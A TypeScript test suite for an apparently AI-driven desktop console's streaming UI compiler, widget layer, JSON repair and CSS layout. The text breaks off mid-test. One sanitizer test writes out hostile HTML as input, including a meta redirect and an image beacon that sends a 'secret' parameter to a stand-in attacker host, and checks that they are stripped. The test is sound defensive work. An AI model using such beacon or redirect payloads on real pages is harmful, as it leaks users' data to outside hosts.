import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import { register } from 'node:module';
import { dirname, resolve } from 'node:path';
import test from 'node:test';
import { fileURLToPath } from 'node:url';
import React from 'react';
import { renderToStaticMarkup } from 'react-dom/server';
import {
  findChromiumBinary,
  launchHeadlessChromium,
  startIsolatedViteServer,
} from './chromium-harness';

(globalThis as { React?: unknown }).React = React;

const LOADER_FLAG = '__hi0IntelligentUiTestLoader__';
if (!(globalThis as Record<string, unknown>)[LOADER_FLAG]) {
  (globalThis as Record<string, unknown>)[LOADER_FLAG] = true;
  const assetLoaderSource = `
export async function resolve(specifier, context, nextResolve) {
  if (specifier.endsWith('?raw')) {
    return nextResolve(specifier.slice(0, -4), context);
  }
  return nextResolve(specifier, context);
}
export async function load(url, context, nextLoad) {
  if (/\\.(svg|png|webp|jpg|jpeg|ico)(\\?.*)?$/i.test(url)) {
    return { format: 'module', shortCircuit: true, source: 'export default ' + JSON.stringify(url) + ';' };
  }
  if (/\\.css(\\?.*)?$/i.test(url)) {
    return { format: 'module', shortCircuit: true, source: 'export default {};' };
  }
  return nextLoad(url, context);
}
`;
  register(
    `data:text/javascript;base64,${Buffer.from(assetLoaderSource, 'utf8').toString('base64')}`,
  );
}

const __dirname = dirname(fileURLToPath(import.meta.url));
const consoleRoot = resolve(__dirname, '..');

test('Preserved interactive state survives mid-stream token deltas, reactive AST formulas, and streaming -> completed transition without state wipe', async () => {
  const { setLocale } = await import('../src/i18n');
  const {
    compileStreamingHi0Ui,
    getHi0UiScopeState,
    resetHi0UiStateStoreForTest,
    resolveInlineHi0UiScopeKey,
    setHi0UiScopeValue,
    snapshotHi0UiDocumentWithState,
  } = await import('../src/managed-agent/intelligent-ui-compiler');
  const { IntelligentUiRenderer } = await import('../src/managed-agent/IntelligentUiRenderer');

  await setLocale('en', { persist: false, syncStorage: false });
  resetHi0UiStateStoreForTest();

  // Token chunk 1: partial streaming JSON with slider streamed in, before metric & checklist arrive
  const partialChunk1 = `{
    "id": "mortgage-sim",
    "title": "Mortgage Scenario",
    "badge": "SIMULATOR",
    "root": {
      "type": "stack",
      "children": [
        { "type": "slider", "stateKey": "principal", "label": "Loan Principal", "min": 100000, "max": 1000000, "defaultValue": 200000 },
        { "type": "metr`;

  const compiled1 = compileStreamingHi0Ui(partialChunk1, { fenceClosed: false });
  assert.equal(compiled1.ok, true);
  assert.equal(compiled1.streaming, true);
  const scopeKey = resolveInlineHi0UiScopeKey(compiled1.document, 'block-0');
  assert.equal(scopeKey, 'inline:id:mortgage-sim');

  const html1 = renderToStaticMarkup(
    React.createElement(IntelligentUiRenderer, {
      document: compiled1.document!,
      scopeKey,
      surface: 'inline',
      streaming: compiled1.streaming,
    }),
  );
  assert.match(html1, /Mortgage Scenario/);
  assert.match(html1, /200,000/);
  assert.match(html1, /data-action="pin-to-desktop"/);
  assert.match(html1, /Live UI/);

  // User drags slider mid-stream to 450,000!
  setHi0UiScopeValue(scopeKey, 'principal', 450000);
  assert.equal(getHi0UiScopeState(scopeKey).principal, 450000);

  // Token chunk 2: rest of the document finishes streaming (`fenceClosed: true`)
  const fullPayload = JSON.stringify({
    id: 'mortgage-sim',
    title: 'Mortgage Scenario',
    badge: 'SIMULATOR',
    root: {
      type: 'stack',
      children: [
        {
          type: 'slider',
          stateKey: 'principal',
          label: 'Loan Principal',
          min: 100000,
          max: 1000000,
          defaultValue: 200000,
        },
        {
          type: 'metric',
          label: 'Annual Interest (5%)',
          expression: 'principal * 0.05',
          format: 'currency',
          tone: 'info',
        },
        {
          type: 'checklist',
          stateKey: 'docs',
          label: 'Closing Checklist',
          items: [
            { id: 'income', label: 'Verify W-2', defaultChecked: true },
            { id: 'appraisal', label: 'Order appraisal', defaultChecked: false },
          ],
        },
      ],
    },
  });

  const compiledFinal = compileStreamingHi0Ui(fullPayload, { fenceClosed: true });
  assert.equal(compiledFinal.ok, true);
  assert.equal(compiledFinal.streaming, false);

  const htmlFinal = renderToStaticMarkup(
    React.createElement(IntelligentUiRenderer, {
      document: compiledFinal.document!,
      scopeKey: resolveInlineHi0UiScopeKey(compiledFinal.document, 'block-0'),
      surface: 'inline',
      streaming: false,
    }),
  );

  // User's 450,000 value is preserved (NOT reset to defaultValue 200,000), and reactive metric evaluates 450,000 * 0.05 = $22,500!
  assert.equal(getHi0UiScopeState(scopeKey).principal, 450000);
  assert.match(htmlFinal, /450,000/);
  assert.match(htmlFinal, /\$22,500/);
  assert.match(htmlFinal, /1\/2/);

  const snapForPin = snapshotHi0UiDocumentWithState(compiledFinal.document!, scopeKey);
  assert.equal(snapForPin.initialState?.principal, 450000);
  assert.deepEqual(snapForPin.initialState?.docs, ['income']);
});

test('ManagedMarkdown renders partial & complete ```hi0-ui blocks inline with Pin to Desktop, and falls back gracefully on invalid closed blocks', async () => {
  const { setLocale } = await import('../src/i18n');
  const { ManagedMarkdown } = await import('../src/managed-agent/ManagedMarkdown');

  await setLocale('zh-Hans', { persist: false, syncStorage: false });

  const streamingMd = [
    '为你生成实时容量看板：',
    '',
    '```hi0-ui',
    '{"id":"cap-card","title":"集群容量预测","root":{"type":"stack","children":[{"type":"sparkline","label":"吞吐趋势","values":[12,18,24,31],"unit":"MB/s"},{"type":"bar-chart","title":"节点负载","items":[{"label":"node-a","value":68',
  ].join('\n');

  const html = renderToStaticMarkup(React.createElement(ManagedMarkdown, { text: streamingMd }));
  assert.match(html, /集群容量预测/);
  assert.match(html, /固定到桌面/);
  assert.match(html, /实时构建/);
  assert.match(html, /<svg[^>]*class="hi0-iui__sparkline-svg"/);
  assert.match(html, /<svg[^>]*class="hi0-iui__barchart-hbar"/);

  // Closed fence with non-schema JSON falls back to normal highlighted code block
  const fallbackMd = '```hi0-ui\n{"hello":"world"}\n```';
  const fallbackHtml = renderToStaticMarkup(
    React.createElement(ManagedMarkdown, { text: fallbackMd }),
  );
  assert.match(fallbackHtml, /hi0-mmd__codeblock/);
});

test('DesktopWidgetLayer keeps Day-0 empty null invariant, renders intelligent-ui widgets, slot move controls, and Reset Pure Desktop', async () => {
  const { setLocale } = await import('../src/i18n');
  const { DesktopWidgetLayer } = await import('../src/managed-agent/DesktopWidgetLayer');

  await setLocale('zh-Hans', { persist: false, syncStorage: false });

  const baseProps = {
    waylandReady: true,
    openWindowCount: 2,
    outputsCount: 4,
    onRemoveWidget: () => undefined,
    onMoveWidgetSlot: () => undefined,
    onClearWidgets: () => undefined,
    onLaunchBrowser: () => undefined,
    onLaunchTerminal: () => undefined,
    onOpenOutputs: () => undefined,
    onOpenWallpapers: () => undefined,
    onOpenSettings: () => undefined,
    onOpenAllApps: () => undefined,
    onLaunchAppById: () => undefined,
    onOpenUrl: () => undefined,
  };

  // Day-0 pure stage: 0 widgets => empty string
  assert.equal(
    renderToStaticMarkup(
      React.createElement(DesktopWidgetLayer, { ...baseProps, widgets: [] }),
    ),
    '',
  );

  // Populated stage with intelligent-ui widget + Reset Pure Desktop
  const html = renderToStaticMarkup(
    React.createElement(DesktopWidgetLayer, {
      ...baseProps,
      widgets: [
        {
          id: 'ricing-monitor',
          kind: 'intelligent-ui',
          slot: 'top-right',
          tone: 'dark',
          updatedAt: 2000,
          ui: {
            version: 1,
            id: 'ricing-monitor',
            title: 'Linux 容器算力监控',
            badge: 'LIVE',
            root: {
              type: 'stack',
              children: [
                { type: 'progress', label: '内存水位', value: 42, max: 100 },
                {
                  type: 'table',
                  filterable: true,
                  columns: [
                    { key: 'proc', label: '进程' },
                    { key: 'mem', label: 'MB', numeric: true },
                  ],
                  rows: [
                    { proc: 'chromium', mem: 312 },
                    { proc: 'foot', mem: 28 },
                  ],
                },
              ],
            },
          },
        },
      ],
    }),
  );

  assert.match(html, /data-kind="intelligent-ui"/);
  assert.match(html, /data-hi0-theme="dark"/);
  assert.match(html, /Linux 容器算力监控/);
  assert.match(html, /data-action="move-widget-slot"/);
  assert.match(html, /data-action="reset-pure-desktop"/);
  assert.match(html, /一键还原纯净桌面/);
});

test('IntelligentUiRenderer & managed-stage.css obey Cloud & Abyss Matte craft (glassBlur: 0px, 0 Sparkles, 0 eval, Token-only CSS)', () => {
  const rendererSrc = readFileSync(
    resolve(consoleRoot, 'src/managed-agent/IntelligentUiRenderer.tsx'),
    'utf8',
  );
  const compilerSrc = readFileSync(
    resolve(consoleRoot, 'src/managed-agent/intelligent-ui-compiler.ts'),
    'utf8',
  );
  const protocolCompilerSrc = readFileSync(
    resolve(consoleRoot, '../../packages/protocol/src/intelligent-ui.ts'),
    'utf8',
  );
  const iuiCss = readFileSync(
    resolve(consoleRoot, 'src/managed-agent/intelligent-ui.css'),
    'utf8',
  );

  assert.match(rendererSrc, /from '\.\.\/ui'/);
  assert.doesNotMatch(rendererSrc, /components\/arc|vendor\/arc/);
  assert.doesNotMatch(rendererSrc, /Sparkles|\u2728/);
  assert.doesNotMatch(compilerSrc, /\beval\s*\(|new\s+Function\b/);
  assert.doesNotMatch(protocolCompilerSrc, /\beval\s*\(|new\s+Function\b/);

  const iuiCssIdx = iuiCss.indexOf('/* ── OpenAI-Style Intelligent UI');
  assert.ok(iuiCssIdx >= 0, 'Expected .hi0-iui section in intelligent-ui.css');
  const iuiCssSlice = iuiCss.slice(iuiCssIdx);
  const forbiddenBlurRe = new RegExp(
    ['backdrop', 'filter'].join('-') + '\\s*:\\s*[^;]*' + 'blur\\s*\\(',
    'i',
  );
  assert.doesNotMatch(iuiCssSlice, forbiddenBlurRe);
  assert.doesNotMatch(
    iuiCssSlice,
    /#[0-9a-fA-F]{3,8}\b/,
    '.hi0-iui CSS must use --hi0-* semantic tokens with zero hardcoded hex colors',
  );
  assert.match(iuiCssSlice, /@media\s*\(prefers-reduced-motion:\s*reduce\)/);
});

test('custom-html desktop widgets enforce strict CSP, referrerPolicy=no-referrer, and strip host-network URLs; ManagedQuestionCard & PasswordField enforce audit invariants', async () => {
  const {
    CUSTOM_WIDGET_IFRAME_CSP,
    DesktopWidgetLayer,
    buildSandboxedHtmlDoc,
    sanitizeCustomWidgetHtmlClient,
  } = await import('../src/managed-agent/DesktopWidgetLayer');

  assert.match(CUSTOM_WIDGET_IFRAME_CSP, /default-src 'none'/);
  assert.match(CUSTOM_WIDGET_IFRAME_CSP, /img-src data:/);
  assert.match(CUSTOM_WIDGET_IFRAME_CSP, /connect-src 'none'/);

  const malicious = [
    '</style></head><meta http-equiv="refresh" content="0;url=https://evil.tld">',
    '<link rel="stylesheet" href="https://evil.tld/a.css">',
    '<img src="https://evil.tld/beacon?secret=1">',
    '<img src="data:image/gif;base64,R0lGODlhAQABAAAAACw=">',
    '<div style="background-image: url(\'https://evil.tld/css\')">Safe Copy</div>',
    '<svg><image href="//evil.tld/p"/></svg>',
  ].join('');
  const cleaned = sanitizeCustomWidgetHtmlClient(malicious);
  assert.doesNotMatch(cleaned, /evil\.tld|<meta\b|<link\b|<\/style|<\/head/i);
  assert.match(cleaned, /data:image\/gif;base64/);

  const doc = buildSandboxedHtmlDoc(malicious, true);
  assert.match(doc, /http-equiv="Content-Security-Policy"/);
  assert.doesNotMatch(doc, /evil\.tld/);

  const layerMarkup = renderToStaticMarkup(
    React.createElement(DesktopWidgetLayer, {
      widgets: [
        {
          id: 'custom-1',
          kind: 'custom-html',
          slot: 'top-left',
          tone: 'dark',
          html: malicious,
          updatedAt: 1,
        },
      ],
      waylandReady: true,
      openWindowCount: 0,
      outputsCount: 0,
      onRemoveWidget: () => undefined,
      onLaunchBrowser: () => undefined,
      onLaunchTerminal: () => undefined,
      onOpenOutputs: () => undefined,
      onOpenWallpapers: () => undefined,
      onOpenSettings: () => undefined,
      onOpenAllApps: () => undefined,
      onLaunchAppById: () => undefined,
      onOpenUrl: () => undefined,
    }),
  );
  assert.match(layerMarkup, /referrerPolicy="no-referrer"/i);
  assert.match(layerMarkup, /sandbox=""/);
  assert.doesNotMatch(layerMarkup, /evil\.tld/);

  // ManagedQuestionCard enforces isTrustedPhysicalEvent across option toggle, Enter submit, answer, and decline
  const qCardSrc = readFileSync(
    resolve(consoleRoot, 'src/managed-agent/ManagedQuestionCard.tsx'),
    'utf8',
  );
  assert.match(qCardSrc, /import\s*\{\s*isTrustedPhysicalEvent\s*\}\s*from '\.\.\/agent-island\/NeedsYouTray'/);
  const guardMatches = qCardSrc.match(/isTrustedPhysicalEvent\(/g) ?? [];
  assert.ok(
    guardMatches.length >= 4,
    `Expected >= 4 isTrustedPhysicalEvent guards in ManagedQuestionCard.tsx, found ${guardMatches.length}`,
  );

  // PasswordField input prevents mid-glyph placeholder clipping against the eye button
  const pwCss = readFileSync(
    resolve(consoleRoot, 'src/components/arc/password-field/password-field.module.css'),
    'utf8',
  );
  assert.match(pwCss, /text-overflow:\s*ellipsis;/);
});

test('Apple Editorial built-in primitives (hero-stat, range-list, donut, callout) compile and render crisply', async () => {
  const { setLocale } = await import('../src/i18n');
  const { compileStreamingHi0Ui } = await import('../src/managed-agent/intelligent-ui-compiler');
  const { IntelligentUiRenderer } = await import('../src/managed-agent/IntelligentUiRenderer');

  await setLocale('zh-Hans', { persist: false, syncStorage: false });

  const editorialWeatherAndSpendDoc = JSON.stringify({
    version: 1,
    id: 'apple-editorial-demo',
    title: '纽约天气与消费画报',
    subtitle: '°C，风速 km/h',
    badge: 'APPLE EDITORIAL',
    root: {
      type: 'stack',
      gap: 'md',
      children: [
        {
          type: 'hero-stat',
          icon: 'sun',
          value: 10,
          unit: '°',
          label: '晴朗',
          detail: '体感 7° · 微风 8 km/h · 湿度 61%',
        },
        {
          type: 'range-list',
          title: '未来七日气温',
          unit: '°',
          palette: 'thermal',
          footnote: 'Data: Open-Meteo.com (CC BY 4.0)',
          items: [
            { label: '今天', icon: 'partly-cloudy', badge: '4%', low: 2, high: 11, current: 10 },
            { label: '周五', icon: 'rain', badge: '35%', low: 3, high: 9 },
            { label: '周六', icon: 'sun', badge: '0%', low: 1, high: 12 },
          ],
        },
        {
          type: 'donut',
          title: '年度饮品消费结构',
          subtitle: '$/person/yr',
          centerValue: '$555',
          centerLabel: '$/yr',
          items: [
            { label: '咖啡', value: 318, displayValue: '$318' },
            { label: '功能饮品', value: 195, displayValue: '$195' },
            { label: '精品茶饮', value: 40, displayValue: '$40' },
            { label: '抹茶', value: 2, displayValue: '$2' },
          ],
        },
        {
          type: 'callout',
          tone: 'warning',
          title: '阅读说明',
          content: '数据按美国 3.4 亿人口折算，用于结构比较参考。',
          items: ['含线下与居家冲泡口径'],
        },
        {
          type: 'row',
          gap: 'md',
          children: [
            {
              type: 'list',
              weight: 2,
              title: '核心亮点',
              ordered: true,
              items: [
                {
                  title: '低糖功能饮品领跑',
                  detail: '适配高频日常消费习惯',
                  meta: '+35%',
                  tone: 'success',
                  sourceUrl: 'https://example.com/beverage-report',
                },
                {
                  title: '精品冷萃茶增速加快',
                  detail: '小批量门店验证后扩量',
                },
              ],
            },
            {
              type: 'timeline',
              weight: 1,
              title: '推进节奏',
              items: [
                { time: 'W1', title: '配方打样', status: 'done' },
                { time: 'W2', title: '内部试饮', status: 'active', detail: '收集每日复购率' },
                { time: 'W4', title: '规模上线', status: 'upcoming' },
              ],
            },
          ],
        },
      ],
    },
  });

  const compiled = compileStreamingHi0Ui(editorialWeatherAndSpendDoc, { fenceClosed: true });
  assert.equal(compiled.ok, true);
  assert.ok(compiled.document);

  const html = renderToStaticMarkup(
    React.createElement(IntelligentUiRenderer, {
      document: compiled.document!,
      scopeKey: 'editorial-demo-scope',
      surface: 'canvas',
    }),
  );

  // Hero stat + sculpted sun vector icon
  assert.match(html, /hi0-iui__hero-stat/);
  assert.match(html, /hi0-iui__icon-sun/);
  assert.match(html, /体感 7°/);

  // Positioned Apple Weather thermal range bars + current-temp dot + attribution footnote
  assert.match(html, /hi0-iui__rangelist" data-palette="thermal" data-has-meta="true"/);
  assert.match(html, /hi0-iui__rangelist-marker/);
  assert.match(html, /Open-Meteo\.com/);
  assert.match(html, /35%/);

  // SVG Donut ring with 5-color series indexing, center total, and <1% auto-format
  assert.match(html, /hi0-iui__donut-svg/);
  assert.match(html, /data-series="0"/);
  assert.match(html, /data-series="3"/);
  assert.match(html, /\$555/);
  assert.match(html, /57%/);
  assert.match(html, /&lt;1%|<1%/);

  // Borderless tinted editorial callout
  assert.match(html, /hi0-iui__callout" data-tone="warning"/);
  assert.match(html, /阅读说明/);
  assert.match(html, /含线下与居家冲泡口径/);

  // A2UI-style weighted asymmetric row (2:1 magazine spread) + ordered list + timeline
  assert.match(html, /data-weighted="true"/);
  assert.match(html, /flex:2 1 0%/);
  assert.match(html, /flex:1 1 0%/);
  assert.match(html, /hi0-iui__list-index[^>]*>01</);
  assert.match(html, /hi0-iui__list-index[^>]*>02</);
  assert.match(html, /hi0-iui__list-btn[^>]*title="https:\/\/example\.com\/beverage-report"/);
  assert.match(html, /hi0-iui__timeline-item" data-status="done"/);
  assert.match(html, /hi0-iui__timeline-item" data-status="active"/);
  assert.match(html, /收集每日复购率/);

  // Intrinsic card size classification: compact weather card vs editorial multi-card vs wide spread/table
  const { classifyHi0UiDocumentSize } = await import(
    '../src/managed-agent/intelligent-ui-compiler'
  );
  assert.equal(classifyHi0UiDocumentSize(compiled.document), 'wide');

  const compactWeather = compileStreamingHi0Ui(
    JSON.stringify({
      version: 1,
      id: 'tokyo-weather-compact',
      title: '东京今日天气',
      root: {
        type: 'stack',
        children: [
          { type: 'hero-stat', icon: 'partly-cloudy', value: '0–11°C', label: '晴间多云' },
          {
            type: 'grid',
            columns: 3,
            children: [
              { type: 'metric', label: '最高', value: '11°C' },
              { type: 'metric', label: '最低', value: '0°C' },
              { type: 'metric', label: '降水', value: '15%' },
            ],
          },
          { type: 'callout', tone: 'info', content: '早晚偏冷，建议穿羽绒服。' },
        ],
      },
    }),
    { fenceClosed: true },
  );
  assert.equal(classifyHi0UiDocumentSize(compactWeather.document), 'compact');

  const editorialMultiCard = compileStreamingHi0Ui(
    JSON.stringify({
      version: 1,
      id: 'two-card-compare',
      title: '方案对比',
      root: {
        type: 'grid',
        columns: 2,
        children: [
          { type: 'card', title: '方案 A', children: [{ type: 'text', content: '低延迟' }] },
          { type: 'card', title: '方案 B', children: [{ type: 'text', content: '高吞吐' }] },
        ],
      },
    }),
    { fenceClosed: true },
  );
  assert.equal(classifyHi0UiDocumentSize(editorialMultiCard.document), 'editorial');

  // Verify range-list subgrid layout CSS prevents column crushing on Chinese labels & bounds
  const iuiCss = readFileSync(
    resolve(consoleRoot, 'src/managed-agent/intelligent-ui.css'),
    'utf8',
  );
  assert.match(iuiCss, /\.hi0-iui__rangelist-row\s*\{[\s\S]*?grid-template-columns:\s*subgrid/);
  assert.match(iuiCss, /\.hi0-iui__rangelist-bound\s*\{[\s\S]*?white-space:\s*nowrap/);
});

test('repairPartialHi0UiJson handles escapes, control chars, trailing commas, and partial primitives identically', async () => {
  const { repairPartialHi0UiJson } = await import(
    '../src/managed-agent/intelligent-ui-compiler'
  );

  // Truncated escape sequence at EOF
  assert.equal(repairPartialHi0UiJson('{"a":"hello\\'), '{"a":"hello"}');

  // Incomplete \uXXXX with even preceding backslashes is stripped; odd backslashes means literal \ followed by u12
  assert.equal(repairPartialHi0UiJson('{"a":"hi\\u12'), '{"a":"hi"}');
  assert.equal(repairPartialHi0UiJson('{"a":"hi\\\\u12'), '{"a":"hi\\\\u12"}');
  assert.equal(repairPartialHi0UiJson('{"a":"hi\\\\\\u1'), '{"a":"hi\\\\"}');

  // Unescaped control characters inside strings are escaped properly
  assert.equal(
    repairPartialHi0UiJson('{"a":"line1\nline2\r\t\x01end"'),
    '{"a":"line1\\nline2\\r\\t\\u0001end"}',
  );

  // Trailing commas in objects, arrays, and at EOF
  assert.equal(repairPartialHi0UiJson('{"a":1,}'), '{"a":1}');
  assert.equal(repairPartialHi0UiJson('{"a":[1,2,]}'), '{"a":[1,2]}');
  assert.equal(repairPartialHi0UiJson('{"a":1,'), '{"a":1}');
  assert.equal(repairPartialHi0UiJson('{"a":[1,2,'), '{"a":[1,2]}');

  // Mid-key and after-colon truncation roll back cleanly
  assert.equal(repairPartialHi0UiJson('{"a":1,"incomp'), '{"a":1}');
  assert.equal(repairPartialHi0UiJson('{"a":1,"b":'), '{"a":1}');

  // Partial primitives: true, false, null, numbers, and invalid primitives
  assert.equal(repairPartialHi0UiJson('{"a":tr'), '{"a":true}');
  assert.equal(repairPartialHi0UiJson('{"a":fal'), '{"a":false}');
  assert.equal(repairPartialHi0UiJson('{"a":nu'), '{"a":null}');
  assert.equal(repairPartialHi0UiJson('{"a":42.'), '{"a":42}');
  assert.equal(repairPartialHi0UiJson('{"a":12.5e+'), '{"a":12.5}');
  assert.equal(repairPartialHi0UiJson('{"a":1,"b":xyz'), '{"a":1}');

  // Complete object ignores trailing non-JSON content
  assert.equal(repairPartialHi0UiJson('{"a":1,"b":[true,false,null]} trailing'), '{"a":1,"b":[true,false,null]}');

  // Empty or non-object input returns null
  assert.equal(repairPartialHi0UiJson(''), null);
  assert.equal(repairPartialHi0UiJson('no braces here'), null);
});

test('compileStreamingHi0Ui deduplicates identical calls via bounded cache and separates fenceClosed states', async () => {
  const { compileStreamingHi0Ui } = await import(
    '../src/managed-agent/intelligent-ui-compiler'
  );

  const partial =
    '{"version":1,"id":"cache-demo","title":"Cache Demo","root":{"type":"stack","children":[{"type":"metric","label":"QPS","value":120';
  const fencedPartial = `\`\`\`hi0-ui\n${partial}`;

  const first = compileStreamingHi0Ui(partial, { fenceClosed: false });
  const second = compileStreamingHi0Ui(fencedPartial, { fenceClosed: false });
  assert.equal(first.ok, true);
  assert.equal(first.streaming, true);
  assert.strictEqual(second, first, 'Duplicate compile with identical cleaned payload must hit cache');

  const completeJson =
    '{"version":1,"id":"cache-demo","title":"Cache Demo","root":{"type":"stack","children":[{"type":"metric","label":"QPS","value":120}]}}';
  const openComplete = compileStreamingHi0Ui(completeJson, { fenceClosed: false });
  const closedComplete = compileStreamingHi0Ui(completeJson, { fenceClosed: true });
  assert.equal(openComplete.ok, true);
  assert.equal(openComplete.streaming, true);
  assert.equal(closedComplete.ok, true);
  assert.equal(closedComplete.streaming, false);
  assert.notStrictEqual(openComplete, closedComplete);

  // Exceeding bounded cache limit evicts older entries cleanly without error
  for (let i = 0; i < 32; i += 1) {
    const res = compileStreamingHi0Ui(
      `{"version":1,"id":"evict-${i}","title":"Card ${i}","root":{"type":"text","content":"v${i}"`,
      { fenceClosed: false },
    );
    assert.equal(res.ok, true);
  }
});

test('spatial-deliverable-store coalesces streaming compiles, flushes on timer & final, cancels timers on dismiss/abort, and preserves interactive state', async () => {
  const {
    getHi0UiScopeState,
    resetHi0UiStateStoreForTest,
    setHi0UiScopeValue,
  } = await import('../src/managed-agent/intelligent-ui-compiler');
  const {
    abortUnfinishedSpatialDeliverable,
    dismissSpatialDeliverable,
    getSpatialDeliverable,
    resetSpatialDeliverableForTest,
    subscribeSpatialDeliverable,
    upsertSpatialDeliverableFromLiveOutput,
  } = await import('../src/managed-agent/spatial-deliverable-store');

  resetHi0UiStateStoreForTest();
  resetSpatialDeliverableForTest();

  let emitCount = 0;
  const unsub = subscribeSpatialDeliverable(() => {
    emitCount += 1;
  });

  try {
    // 1. First streaming chunk compiles immediately (prevForId?.document is null)
    const chunk1 =
      '```hi0-ui\n{"version":1,"id":"throttled-sim","title":"Throttled Sim","root":{"type":"stack","children":[{"type":"slider","stateKey":"rate","label":"Rate","min":1,"max":100,"defaultValue":25}';
    const item1 = upsertSpatialDeliverableFromLiveOutput({
      outputId: 'out_throttle_1',
      text: chunk1,
      final: false,
    });
    assert.ok(item1?.document);
    assert.equal(emitCount, 1);
    const scopeKey = item1.scopeKey;

    // User interacts mid-stream
    setHi0UiScopeValue(scopeKey, 'rate', 80);

    // 2. Immediate follow-up delta within throttle window appends rawText/rawHi0UiCode without recompiling or spamming emitChange
    const chunk2 = `${chunk1},{"type":"metric","label":"Scaled","expression":"rate * 2"}`;
    const item2 = upsertSpatialDeliverableFromLiveOutput({
      outputId: 'out_throttle_1',
      text: chunk2,
      final: false,
    });
    assert.ok(item2);
    assert.equal(item2.rawText, chunk2);
    assert.match(item2.rawHi0UiCode, /Scaled/);
    assert.strictEqual(item2.document, item1.document, 'Throttled delta should keep previous document until trailing tick');
    assert.equal(emitCount, 1, 'Throttled delta should not emit redundant store updates');

    // 3. Wait for trailing throttle tick to flush compilation
    await new Promise((resolve) => setTimeout(resolve, 95));
    const afterTick = getSpatialDeliverable();
    assert.ok(afterTick?.document);
    assert.notStrictEqual(afterTick.document, item1.document, 'Trailing throttle tick must flush latest document');
    assert.equal(emitCount, 2);
    assert.equal(getHi0UiScopeState(scopeKey).rate, 80, 'Interactive state must survive throttled tick');

    // 4. Another rapid delta followed immediately by final: true flushes synchronously and cancels pending timer
    const chunk3 = `${chunk2},{"type":"text","content":"Intermediate"}`;
    upsertSpatialDeliverableFromLiveOutput({
      outputId: 'out_throttle_1',
      text: chunk3,
      final: false,
    });
    const finalText = `${chunk2},{"type":"text","content":"Completed"}]}}\n\`\`\``;
    const finalItem = upsertSpatialDeliverableFromLiveOutput({
      outputId: 'out_throttle_1',
      text: finalText,
      final: true,
    });
    assert.ok(finalItem?.document);
    assert.equal(finalItem.final, true);
    assert.equal(finalItem.streaming, false);
    const emitCountAtFinal = emitCount;
    assert.equal(getHi0UiScopeState(scopeKey).rate, 80, 'Interactive state must survive final flush');

    // Ensure no late timer fires after finalize
    await new Promise((resolve) => setTimeout(resolve, 95));
    assert.equal(emitCount, emitCountAtFinal, 'Pending throttle timer must be cleared on final flush');

    // 5. Dismissing while a throttle timer is pending must cancel the timer and emit no stale updates
    upsertSpatialDeliverableFromLiveOutput({
      outputId: 'out_dismiss_cancel',
      text: chunk1,
      final: false,
    });
    upsertSpatialDeliverableFromLiveOutput({
      outputId: 'out_dismiss_cancel',
      text: chunk2,
      final: false,
    });
    dismissSpatialDeliverable('out_dismiss_cancel');
    const emitCountAfterDismiss = emitCount;
    await new Promise((resolve) => setTimeout(resolve, 95));
    assert.equal(emitCount, emitCountAfterDismiss, 'Dismiss must cancel pending throttle timer');

    // 6. Aborting an unfinished deliverable must cancel any pending throttle timer
    upsertSpatialDeliverableFromLiveOutput({
      outputId: 'out_abort_cancel',
      status: 'synthesizing',
      title: 'Pending Card',
      final: false,
    });
    assert.equal(abortUnfinishedSpatialDeliverable('out_abort_cancel'), true);
    const emitCountAfterAbort = emitCount;
    await new Promise((resolve) => setTimeout(resolve, 95));
    assert.equal(emitCount, emitCountAfterAbort, 'Abort must cancel pending throttle timer');
  } finally {
    unsub();
    resetSpatialDeliverableForTest();
  }
});

async function waitForCondition<T>(
  fn: () => Promise<T>,
  predicate: (v: T) => boolean,
  timeoutMs = 8000,
): Promise<T> {
  const start = Date.now();
  while (Date.now() - start < timeoutMs) {
    const val = await fn();
    if (predicate(val)) return val;
    await new Promise((r) => setTimeout(r, 25));
  }
  return fn();
}

function readCssPxProp(css: string, selector: string, prop: string): number {
  const escapedSelector = selector.replace(/[.*+?^${}()|[\]\\]/g, '\\$&');
  const blockMatch = css.match(new RegExp(`^${escapedSelector}\\s*\\{([^}]*)\\}`, 'm'));
  assert.ok(blockMatch, `Expected CSS rule for ${selector}`);
  const propMatch = blockMatch[1].match(new RegExp(`\\b${prop}:\\s*(\\d+(?:\\.\\d+)?)px\\s*;`));
  assert.ok(propMatch, `Expected ${prop}: <N>px inside ${selector}`);
  return Number(propMatch[1]);
}

test('managed-stage.css widget slot coordinates clear .hi0-dwidget-reset-pill, Hi0WorkspaceStrip, and Hi0ShellRail', () => {
  const stageCss = readFileSync(
    resolve(consoleRoot, 'src/managed-agent/managed-stage.css'),
    'utf8',
  );
  const railCss = readFileSync(
    resolve(consoleRoot, 'src/managed-agent/hi0-shell-rail.css'),
    'utf8',
  );
  const stripCss = readFileSync(
    resolve(consoleRoot, 'src/managed-agent/hi0-workspace-strip.css'),
    'utf8',
  );
  const appSrc = readFileSync(resolve(consoleRoot, 'src/App.tsx'), 'utf8');

  const resetPillTop = readCssPxProp(stageCss, '.hi0-dwidget-reset-pill', 'top');
  const resetPillHeight = readCssPxProp(stageCss, '.hi0-dwidget-reset-pill', 'height');
  const topRightTop = readCssPxProp(stageCss, '.hi0-dwidget-slot--top-right', 'top');
  assert.equal(topRightTop, 86);
  assert.ok(
    topRightTop >= resetPillTop + resetPillHeight + 12,
    `Expected .hi0-dwidget-slot--top-right top (${topRightTop}px) to leave >= 12px gap below .hi0-dwidget-reset-pill (${resetPillTop + resetPillHeight}px)`,
  );

  // Left slots clear Hi0ShellRail (left: 14px + width: 54px + 16px gap = 84px)
  const railLeft = readCssPxProp(railCss, '.hi0-m3-rail', 'left');
  const railWidthMatch = railCss.match(/--hi0-shell-rail-width:\s*(\d+)px/);
  assert.ok(railWidthMatch, 'Expected --hi0-shell-rail-width in hi0-shell-rail.css');
  const railSafeLeft = railLeft + Number(railWidthMatch[1]) + 16;
  const topLeft = readCssPxProp(stageCss, '.hi0-dwidget-slot--top-left', 'left');
  const middleLeft = readCssPxProp(stageCss, '.hi0-dwidget-slot--middle-left', 'left');
  const bottomLeft = readCssPxProp(stageCss, '.hi0-dwidget-slot--bottom-left', 'left');
  assert.equal(topLeft, railSafeLeft);
  assert.equal(middleLeft, railSafeLeft);
  assert.equal(bottomLeft, railSafeLeft);

  // Top-left slot clears Hi0WorkspaceStrip (top: 12px + height: 42px + 16px gap = 70px)
  const stripTop = readCssPxProp(stripCss, '.hi0-workspace-strip-host', 'top');
  const stripHeight = readCssPxProp(stripCss, '.hi0-workspace-strip', 'height');
  const topLeftTop = readCssPxProp(stageCss, '.hi0-dwidget-slot--top-left', 'top');
  assert.equal(topLeftTop, stripTop + stripHeight + 16);

